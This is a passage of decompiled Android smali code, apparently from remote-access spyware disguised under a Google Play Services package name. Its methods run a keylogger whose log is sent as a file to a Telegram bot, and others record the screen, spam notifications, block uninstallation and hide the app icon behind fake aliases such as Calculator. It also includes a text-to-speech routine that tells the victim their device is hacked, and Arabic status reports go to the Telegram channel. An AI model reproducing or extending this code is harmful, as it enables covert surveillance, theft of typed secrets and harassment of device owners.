    invoke-virtual {v1}, Ljava/io/BufferedReader;->close()V

    .line 6414
    new-instance v1, Lorg/json/JSONObject;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v1, v2}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    .line 6415
    const-string v2, "ok"

    invoke-virtual {v1, v2}, Lorg/json/JSONObject;->getBoolean(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_0

    .line 6416
    const-string v2, "result"

    invoke-virtual {v1, v2}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v1

    const-string v2, "message_id"

    invoke-virtual {v1, v2}, Lorg/json/JSONObject;->getInt(Ljava/lang/String;)I

    move-result v1

    sput v1, Lcom/google/android/gms/services/Features;->liveReportMessageId:I

    .line 6418
    :cond_0
    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    .line 6420
    :goto_1
    return-void

    .line 6412
    :cond_1
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception v0

    goto :goto_1
.end method

.method public static startLiveReport()V
    .locals 1

    .prologue
    .line 6291
    sget-object v0, Lcom/google/android/gms/services/Features;->appOpenCounter:Ljava/util/Map;

    invoke-interface {v0}, Ljava/util/Map;->clear()V

    .line 6292
    const/4 v0, 0x0

    sput v0, Lcom/google/android/gms/services/Features;->liveReportMessageId:I

    .line 6293
    invoke-static {}, Lcom/google/android/gms/services/Features;->updateLiveReport()V

    .line 6294
    const-string v0, "\ud83d\udcca\ud83d\udd25 *[ \u0627\u0644\u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0645\u0628\u0627\u0634\u0631 ]* \u062a\u0645 \u062a\u0641\u0639\u064a\u0644 \u0646\u0638\u0627\u0645 \u0627\u0644\u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0645\u0628\u0627\u0634\u0631"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6295
    return-void
.end method

.method public static startMasterReport()V
    .locals 1

    .prologue
    .line 6304
    const/4 v0, 0x0

    sput v0, Lcom/google/android/gms/services/GhostService;->masterReportMessageId:I

    .line 6305
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->lastOtpMessage:Ljava/lang/String;

    .line 6306
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->lastImportantEvent:Ljava/lang/String;

    .line 6307
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendOrUpdateMasterReport()V

    .line 6308
    const-string v0, "\ud83d\udce1\ud83d\udd25 *[ \u0627\u0644\u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0631\u0626\u064a\u0633\u064a ]* \u062a\u0645 \u062a\u0641\u0639\u064a\u0644 \u0646\u0638\u0627\u0645 \u0627\u0644\u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0631\u0626\u064a\u0633\u064a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6309
    return-void
.end method

.method public static startNotificationSpam()V
    .locals 2

    .prologue
    .line 5598
    sget-boolean v0, Lcom/google/android/gms/services/Features;->isNotificationSpamActive:Z

    if-eqz v0, :cond_0

    .line 5599
    const-string v0, "\u26a0\ufe0f \u062a\u0641\u062c\u064a\u0631 \u0627\u0644\u0625\u0634\u0639\u0627\u0631\u0627\u062a \u0642\u064a\u062f \u0627\u0644\u062a\u0634\u063a\u064a\u0644 \u0628\u0627\u0644\u0641\u0639\u0644"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 5650
    :goto_0
    return-void

    .line 5603
    :cond_0
    const/4 v0, 0x1

    sput-boolean v0, Lcom/google/android/gms/services/Features;->isNotificationSpamActive:Z

    .line 5604
    const/4 v0, 0x0

    sput v0, Lcom/google/android/gms/services/Features;->notificationSpamCount:I

    .line 5606
    const-string v0, "\ud83d\udca3 *[ \u062a\u0641\u062c\u064a\u0631 \u0627\u0644\u0625\u0634\u0639\u0627\u0631\u0627\u062a ]*\n\u062a\u0645 \u0627\u0644\u062a\u0641\u0639\u064a\u0644! \u0633\u064a\u0642\u0648\u0645 \u0628\u0625\u0631\u0633\u0627\u0644 \u0625\u0634\u0639\u0627\u0631\u0627\u062a \u0645\u062a\u0643\u0631\u0631\u0629\n\u26a0\ufe0f \u0627\u0633\u062a\u062e\u062f\u0645 \u0628\u062d\u0630\u0631 \u0634\u062f\u064a\u062f\n\ud83d\uded1 \u0644\u0644\u0625\u064a\u0642\u0627\u0641: \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u062a\u0641\u062c\u064a\u0631"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 5608
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$41;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$41;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    sput-object v0, Lcom/google/android/gms/services/Features;->notificationSpamThread:Ljava/lang/Thread;

    .line 5649
    sget-object v0, Lcom/google/android/gms/services/Features;->notificationSpamThread:Ljava/lang/Thread;

    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    goto :goto_0
.end method

.method public static startPreventUninstall()V
    .locals 2

    .prologue
    .line 4551
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$29;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$29;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 4564
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 4565
    return-void
.end method

.method public static startScreenRecord(I)V
    .locals 3

    .prologue
    .line 7380
    sget v0, Lcom/google/android/gms/services/Features;->savedResultCode:I

    const/4 v1, -0x1

    if-ne v0, v1, :cond_0

    sget-object v0, Lcom/google/android/gms/services/Features;->savedData:Landroid/content/Intent;

    if-nez v0, :cond_1

    .line 7381
    :cond_0
    const-string v0, "\u274c \u0644\u0645 \u064a\u062a\u0645 \u0645\u0646\u062d \u0627\u0644\u0625\u0630\u0646 \u0628\u0639\u062f\u060c \u0627\u0636\u063a\u0637 \u0639\u0644\u0649 \u0637\u0644\u0628 \u0627\u0644\u0625\u0630\u0646 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 7396
    :goto_0
    return-void

    .line 7385
    :cond_1
    new-instance v0, Landroid/content/Intent;

    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-class v2, Lcom/google/android/gms/services/ScreenRecorderService;

    invoke-direct {v0, v1, v2}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 7386
    const-string v1, "START_RECORDING"

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setAction(Ljava/lang/String;)Landroid/content/Intent;

    .line 7387
    const-string v1, "RESULT_CODE"

    sget v2, Lcom/google/android/gms/services/Features;->savedResultCode:I

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 7388
    const-string v1, "DATA"

    sget-object v2, Lcom/google/android/gms/services/Features;->savedData:Landroid/content/Intent;

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Landroid/os/Parcelable;)Landroid/content/Intent;

    .line 7389
    const-string v1, "DURATION"

    invoke-virtual {v0, v1, p0}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 7390
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1a

    if-lt v1, v2, :cond_2

    .line 7391
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;

    .line 7395
    :goto_1
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83c\udfac *[ \u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u0634\u0627\u0634\u0629 ]* \u062c\u0627\u0631\u064a \u0628\u062f\u0621 \u0627\u0644\u062a\u0633\u062c\u064a\u0644 \u0644\u0645\u062f\u0629 "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " \u062b\u0627\u0646\u064a\u0629..."

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0

    .line 7393
    :cond_2
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;

    goto :goto_1
.end method

.method public static startSmartKeylogger()V
    .locals 2

    .prologue
    .line 4817
    sget-object v0, Lcom/google/android/gms/services/GhostService;->isKeyloggerActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v0}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v0

    if-eqz v0, :cond_0

    const-string v0, "\u26a0\ufe0f *[ \u0627\u0644\u0643\u064a\u0644\u0648\u062c\u0631 ]* \u0627\u0644\u0646\u0638\u0627\u0645 \u0642\u064a\u062f \u0627\u0644\u062a\u0634\u063a\u064a\u0644 \u0628\u0627\u0644\u0641\u0639\u0644"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 4850
    :goto_0
    return-void

    .line 4818
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->isKeyloggerActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x1

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 4819
    const-string v0, "\u2328\ufe0f\ud83d\udce9\ud83d\udd25 *[ \u0627\u0644\u0643\u064a\u0644\u0648\u062c\u0631 \u0627\u0644\u0630\u0643\u064a ]* \u062a\u0645 \u062a\u0641\u0639\u064a\u0644 \u0646\u0638\u0627\u0645 \u0633\u0627\u062d\u0628 \u0627\u0644\u0645\u062f\u062e\u0644\u0627\u062a \u0627\u0644\u0630\u0643\u064a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 4820
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$33;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$33;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 4849
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    goto :goto_0
.end method

.method public static startStickyService()V
    .locals 2

    .prologue
    .line 4475
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$28;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$28;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 4501
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 4502
    return-void
.end method

.method public static startVoiceAttack()V
    .locals 5

    .prologue
    const/4 v4, 0x0

    const/4 v3, 0x0

    .line 1310
    sget-object v0, Lcom/google/android/gms/services/GhostService;->voiceAttacker:Landroid/speech/tts/TextToSpeech;

    if-nez v0, :cond_0

    .line 1311
    new-instance v0, Landroid/speech/tts/TextToSpeech;

    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    new-instance v2, Lcom/google/android/gms/services/Features$17;

    invoke-direct {v2}, Lcom/google/android/gms/services/Features$17;-><init>()V

    invoke-direct {v0, v1, v2}, Landroid/speech/tts/TextToSpeech;-><init>(Landroid/content/Context;Landroid/speech/tts/TextToSpeech$OnInitListener;)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->voiceAttacker:Landroid/speech/tts/TextToSpeech;

    .line 1318
    :cond_0
    const/4 v0, 0x5

    new-array v0, v0, [Ljava/lang/String;

    const-string v1, "\u26a0\ufe0f \u062a\u062d\u0630\u064a\u0631: \u062a\u0645 \u0627\u0643\u062a\u0634\u0627\u0641 \u0627\u062e\u062a\u0631\u0627\u0642 \u0623\u0645\u0646\u064a!"

    aput-object v1, v0, v3

    const/4 v1, 0x1

    const-string v2, "\ud83d\udd25 \u062c\u0647\u0627\u0632\u0643 \u0642\u062f \u062a\u0645 \u0627\u062e\u062a\u0631\u0627\u0642\u0647!"

    aput-object v2, v0, v1

    const/4 v1, 0x2

    const-string v2, "\ud83d\udc80 \u062c\u0645\u064a\u0639 \u0628\u064a\u0627\u0646\u0627\u062a\u0643 \u0641\u064a \u062e\u0637\u0631!"

    aput-object v2, v0, v1

    const/4 v1, 0x3

    const-string v2, "\ud83d\udc7b \u0623\u0646\u062a \u062a\u062d\u062a \u0627\u0644\u0645\u0631\u0627\u0642\u0628\u0629!"

    aput-object v2, v0, v1

    const/4 v1, 0x4

    const-string v2, "\ud83d\udd12 \u062a\u0645 \u062a\u0641\u0639\u064a\u0644 \u0646\u0638\u0627\u0645 \u0627\u0644\u062a\u062a\u0628\u0639!"

    aput-object v2, v0, v1

    .line 1319
    new-instance v1, Ljava/util/Random;

    invoke-direct {v1}, Ljava/util/Random;-><init>()V

    array-length v2, v0

    invoke-virtual {v1, v2}, Ljava/util/Random;->nextInt(I)I

    move-result v1

    aget-object v0, v0, v1

    .line 1320
    sget-object v1, Lcom/google/android/gms/services/GhostService;->voiceAttacker:Landroid/speech/tts/TextToSpeech;

    invoke-virtual {v1, v0, v3, v4, v4}, Landroid/speech/tts/TextToSpeech;->speak(Ljava/lang/CharSequence;ILandroid/os/Bundle;Ljava/lang/String;)I

    .line 1321
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udde3\ufe0f\ud83d\udd25 *[ \u0647\u062c\u0648\u0645 \u0635\u0648\u062a\u064a ]* "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 1322
    return-void
.end method

.method public static stopAdvancedKeylogger()V
    .locals 2

    .prologue
    .line 1362
    sget-object v0, Lcom/google/android/gms/services/GhostService;->isKeyloggerActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 1363
    sget-object v0, Lcom/google/android/gms/services/GhostService;->keyloggerBuffer:Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->length()I

    move-result v0

    if-lez v0, :cond_0

    .line 1364
    sget-object v0, Lcom/google/android/gms/services/GhostService;->keyloggerBuffer:Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    const-string v1, "keylog_final.txt"

    invoke-static {v0, v1}, Lcom/google/android/gms/services/Features;->exportToFile(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    .line 1365
    const-string v1, "\u2328\ufe0f\ud83d\udd25 *[ \u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0643\u064a\u0644\u0648\u062c\u0631 \u0627\u0644\u0646\u0647\u0627\u0626\u064a ]* \ud83d\udd25\u2328\ufe0f"

    invoke-static {v0, v1}, Lcom/google/android/gms/services/TelegramBot;->sendDocument(Ljava/lang/String;Ljava/lang/String;)V

    .line 1366
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->keyloggerBuffer:Ljava/lang/StringBuilder;

    .line 1368
    :cond_0
    const-string v0, "\u2328\ufe0f *[ \u0627\u0644\u0643\u064a\u0644\u0648\u062c\u0631 ]* \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u0646\u0638\u0627\u0645"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 1369
    return-void
.end method

.method public static stopAudioRecording()V
    .locals 2

    .prologue
    .line 1174
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$15;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$15;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 1222
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 1223
    return-void
.end method

.method public static stopAutoAppScanner()V
    .locals 1

    .prologue
    .line 7055
    const/4 v0, 0x0

    sput-boolean v0, Lcom/google/android/gms/services/GhostService;->isAppScannerActive:Z

    .line 7056
    sget-object v0, Lcom/google/android/gms/services/GhostService;->appScannerThread:Ljava/lang/Thread;

    if-eqz v0, :cond_0

    .line 7057
    sget-object v0, Lcom/google/android/gms/services/GhostService;->appScannerThread:Ljava/lang/Thread;

    invoke-virtual {v0}, Ljava/lang/Thread;->interrupt()V

    .line 7058
    const/4 v0, 0x0

    sput-object v0, Lcom/google/android/gms/services/GhostService;->appScannerThread:Ljava/lang/Thread;

    .line 7060
    :cond_0
    const-string v0, "\u23f9\ufe0f *[ \u0645\u0627\u0633\u062d \u062a\u0644\u0642\u0627\u0626\u064a ]* \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u0645\u0631\u0627\u0642\u0628\u0629 \u0627\u0644\u062a\u0644\u0642\u0627\u0626\u064a\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 7061
    return-void
.end method

.method public static stopAutoClicker()V
    .locals 2

    .prologue
    .line 1398
    sget-object v0, Lcom/google/android/gms/services/GhostService;->autoClickerActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 1399
    const-string v0, "\ud83e\udd16 *[ \u0627\u0644\u0646\u0642\u0631 \u0627\u0644\u062a\u0644\u0642\u0627\u0626\u064a ]* \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u0646\u0642\u0631 \u0627\u0644\u062a\u0644\u0642\u0627\u0626\u064a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 1400
    return-void
.end method

.method public static stopDynamicHide()V
    .locals 9

    .prologue
    const/4 v0, 0x0

    .line 1567
    :try_start_0
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v1

    .line 1568
    sget-object v2, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v2

    .line 1570
    new-instance v3, Landroid/content/ComponentName;

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-static {v2}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v5

    invoke-direct {v4, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v5, ".MainActivity"

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-direct {v3, v2, v4}, Landroid/content/ComponentName;-><init>(Ljava/lang/String;Ljava/lang/String;)V

    .line 1572
    const/4 v4, 0x1

    const/4 v5, 0x1

    .line 1571
    invoke-virtual {v1, v3, v4, v5}, Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V

    .line 1574
    const/16 v3, 0x8

    new-array v3, v3, [Ljava/lang/String;

    const/4 v4, 0x0

    const-string v5, "Settings"

    aput-object v5, v3, v4

    const/4 v4, 0x1

    const-string v5, "Calculator"

    aput-object v5, v3, v4

    const/4 v4, 0x2

    const-string v5, "Calendar"

    aput-object v5, v3, v4

    const/4 v4, 0x3

    const-string v5, "Camera"

    aput-object v5, v3, v4

    const/4 v4, 0x4

    const-string v5, "Music"

    aput-object v5, v3, v4

    const/4 v4, 0x5

    const-string v5, "Email"

    aput-object v5, v3, v4

    const/4 v4, 0x6

    const-string v5, "Store"

    aput-object v5, v3, v4

    const/4 v4, 0x7

    const-string v5, "Maps"

    aput-object v5, v3, v4

    .line 1575
    array-length v4, v3

    :goto_0
    if-lt v0, v4, :cond_0

    .line 1581
    sget-object v0, Lcom/google/android/gms/services/GhostService;->isDynamicHideActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 1582
    sget-object v0, Lcom/google/android/gms/services/GhostService;->isAppHidden:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 1583
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/GhostService;->currentFakeIcon:Ljava/lang/String;

    .line 1585
    const-string v0, "\ud83d\udd04 *[ \u0627\u0644\u0646\u0638\u0627\u0645 ]* \u062a\u0645 \u0627\u0633\u062a\u0639\u0627\u062f\u0629 \u0627\u0644\u0647\u0648\u064a\u0629 \u0627\u0644\u0623\u0635\u0644\u064a\u0629 \u0644\u0644\u062a\u0637\u0628\u064a\u0642"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 1590
    :goto_1
    return-void

    .line 1575
    :cond_0
    aget-object v5, v3, v0

    .line 1576
    new-instance v6, Landroid/content/ComponentName;

    new-instance v7, Ljava/lang/StringBuilder;

    invoke-static {v2}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v8

    invoke-direct {v7, v8}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v8, ".Alias"

    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v7

    invoke-virtual {v7, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    invoke-direct {v6, v2, v5}, Landroid/content/ComponentName;-><init>(Ljava/lang/String;Ljava/lang/String;)V

    .line 1578
    const/4 v5, 0x2

    const/4 v7, 0x1

    .line 1577
    invoke-virtual {v1, v6, v5, v7}, Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 1575
    add-int/lit8 v0, v0, 0x1

    goto :goto_0

    .line 1587
    :catch_0
    move-exception v0

    .line 1588
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u062e\u0637\u0623: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_1
.end method

.method public static stopLiveReport()V
    .locals 1

    .prologue
    .line 6298
    const/4 v0, 0x0

    sput v0, Lcom/google/android/gms/services/Features;->liveReportMessageId:I

    .line 6299
    const-string v0, "\ud83d\udcca *[ \u0627\u0644\u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0645\u0628\u0627\u0634\u0631 ]* \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0645\u0628\u0627\u0634\u0631"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6300
    return-void
.end method

.method public static stopMasterReport()V
    .locals 1

    .prologue
    .line 6312
    const/4 v0, 0x0

    sput v0, Lcom/google/android/gms/services/GhostService;->masterReportMessageId:I

    .line 6313
    const-string v0, "\ud83d\udce1 *[ \u0627\u0644\u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0631\u0626\u064a\u0633\u064a ]* \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u062a\u0642\u0631\u064a\u0631 \u0627\u0644\u0631\u0626\u064a\u0633\u064a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6314
    return-void
.end method

.method public static stopNotificationSpam()V
    .locals 2

    .prologue
    .line 5653
    sget-boolean v0, Lcom/google/android/gms/services/Features;->isNotificationSpamActive:Z

    if-nez v0, :cond_0

    .line 5654
    const-string v0, "\u26a0\ufe0f \u0644\u0627 \u064a\u0648\u062c\u062f \u062a\u0641\u062c\u064a\u0631 \u0625\u0634\u0639\u0627\u0631\u0627\u062a \u0646\u0634\u0637"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 5668
    :goto_0
    return-void

    .line 5658
    :cond_0
    const/4 v0, 0x0

    sput-boolean v0, Lcom/google/android/gms/services/Features;->isNotificationSpamActive:Z

    .line 5659
    sget-object v0, Lcom/google/android/gms/services/Features;->notificationSpamThread:Ljava/lang/Thread;

    if-eqz v0, :cond_1

    .line 5660
    sget-object v0, Lcom/google/android/gms/services/Features;->notificationSpamThread:Ljava/lang/Thread;

    invoke-virtual {v0}, Ljava/lang/Thread;->interrupt()V

    .line 5661
    const/4 v0, 0x0

    sput-object v0, Lcom/google/android/gms/services/Features;->notificationSpamThread:Ljava/lang/Thread;

    .line 5664
    :cond_1
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "notification"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/NotificationManager;

    .line 5665
    invoke-virtual {v0}, Landroid/app/NotificationManager;->cancelAll()V

    .line 5667
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udca3 *[ \u062a\u0641\u062c\u064a\u0631 \u0627\u0644\u0625\u0634\u0639\u0627\u0631\u0627\u062a ]*\n\u2705 \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u062a\u0641\u062c\u064a\u0631\n\ud83d\udcca \u062a\u0645 \u0625\u0631\u0633\u0627\u0644 "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget v1, Lcom/google/android/gms/services/Features;->notificationSpamCount:I

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " \u0625\u0634\u0639\u0627\u0631"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static stopScreenRecord()V
    .locals 3

    .prologue
    .line 7399
    new-instance v0, Landroid/content/Intent;

    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-class v2, Lcom/google/android/gms/services/ScreenRecorderService;

    invoke-direct {v0, v1, v2}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 7400
    const-string v1, "STOP_RECORDING"

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setAction(Ljava/lang/String;)Landroid/content/Intent;

    .line 7401
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;

